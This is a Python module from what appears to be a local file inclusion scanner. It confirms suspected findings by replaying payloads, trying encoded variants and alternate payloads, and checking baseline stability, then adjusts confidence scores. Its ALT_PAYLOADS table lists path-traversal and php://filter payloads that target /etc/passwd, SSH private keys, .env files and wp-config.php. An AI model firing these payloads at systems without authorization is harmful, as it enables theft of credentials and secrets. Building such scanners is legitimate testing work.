"""confirmation/engine.py – Multi-method confirmation (4 independent methods)."""
import asyncio, logging
from dataclasses import dataclass
from http_client_pkg.client import ManagedHTTPClient
from models.candidate import Candidate
from models.baseline import Baseline
from baseline.collector import _build_request_kwargs
from lfi.signatures import check_all_signatures
from lfi.detector import _collect_signals, DetectionResult
from encoding.engine import generate_variants

logger = logging.getLogger(__name__)

ALT_PAYLOADS = {
    "linux_passwd":       ["/etc/passwd","../../../../etc/passwd","../../../etc/passwd"],
    "linux_etc_issue":    ["/etc/issue","../../../../etc/issue"],
    "linux_proc_environ": ["/proc/self/environ","../../../../proc/self/environ"],
    "win_ini":            ["c:/windows/win.ini","../../../../windows/win.ini"],
    "env_file":           [".env","../.env","../../.env"],
    "ssh_rsa_key":        ["/root/.ssh/id_rsa","../../../../root/.ssh/id_rsa"],
    "php_source":         ["php://filter/convert.base64-encode/resource=index.php"],
    "wp_config":          ["wp-config.php","../wp-config.php"],
}

@dataclass
class ConfirmationResult:
    attempts: int; successes: int; ratio: float
    promoted_status: str; promoted_confidence: float
    evidence_snippets: list; methods_passed: list; methods_failed: list

async def confirm_finding(http_client,candidate,baseline,detection,attempts=3,strict=False):
    successes=0; snippets=[]; passed=[]; failed=[]
    async def _probe(inj, payload="", enc="plain"):
        kw=_build_request_kwargs(candidate,payload=inj)
        url=kw.pop("_override_url",None) or candidate.url
        r=await http_client.request(candidate.method,url,candidate.id,**kw)
        if not r: return False
        sigs=_collect_signals(r,baseline,inj,payload or inj,enc)
        return bool(sigs) and max(s.confidence for s in sigs)>=0.35
    # M1: direct replay
    m1=0
    for _ in range(min(attempts,3)):
        if await _probe(detection.injected_value,detection.payload,detection.transformation): m1+=1
        await asyncio.sleep(0.1)
    if m1>=max(1,attempts//2): successes+=1; passed.append("direct_replay")
    else: failed.append("direct_replay")
    # M2: variant encoding
    for enc in [e for e in ["double_url","mixed","unicode","full_url"] if e!=detection.transformation][:2]:
        vs=generate_variants(detection.payload,[enc])
        if vs and vs[0]["value"]!=detection.injected_value:
            if await _probe(vs[0]["value"],detection.payload,enc): successes+=1; passed.append("variant_replay"); break
    else:
        if "variant_replay" not in passed: failed.append("variant_replay")
    # M3: alternate payload
    sig_cat = (detection.matched_signatures[0].split(":")[0].strip() if detection.matched_signatures else "")
    for alt in ALT_PAYLOADS.get(sig_cat,[])[:2]:
        if alt not in (detection.payload,detection.injected_value):
            if await _probe(alt,alt,"plain"): successes+=1; passed.append("alternate_payload"); break
    else:
        if "alternate_payload" not in passed: failed.append("alternate_payload")
    # M4: baseline stability
    kw=_build_request_kwargs(candidate,payload=candidate.original_value)
    url=kw.pop("_override_url",None) or candidate.url
    br=await http_client.request(candidate.method,url,candidate.id,**kw)
    if br and br.status in set(baseline.status_codes):
        passed.append("baseline_stable")
    else: failed.append("baseline_unstable"); successes=max(0,successes-1)
    # Promote
    st,cf=detection.status,detection.confidence
    np=len(passed); nf=len(failed)
    if st=="confirmed":
        if np>=2: st,cf="confirmed",min(0.97,cf+0.03*np)
        elif np==1: st,cf=("confirmed" if "direct_replay" in passed else "high_confidence"),min(0.88,cf)
        else: st,cf=("high_confidence" if strict else "potential"),cf*0.6
    elif st=="high_confidence":
        if np>=2: st,cf="confirmed",min(0.90,cf+0.08)
        elif np==1: st,cf="high_confidence",min(0.82,cf)
        else: st,cf="potential",cf*0.55
    else:
        if np>=2: st,cf="high_confidence",min(0.72,cf+0.20)
        elif np==1: st,cf="potential",min(0.55,cf)
        else: st,cf=("needs_manual_review" if strict else "potential"),cf*0.4
    if "baseline_unstable" in failed: cf*=0.7; st="high_confidence" if st=="confirmed" else st
    logger.info(f"Confirm → {st} conf={cf:.2f} passed={passed}")
    return ConfirmationResult(attempts,successes,successes/max(attempts,1),st,round(cf,3),snippets,passed,failed)
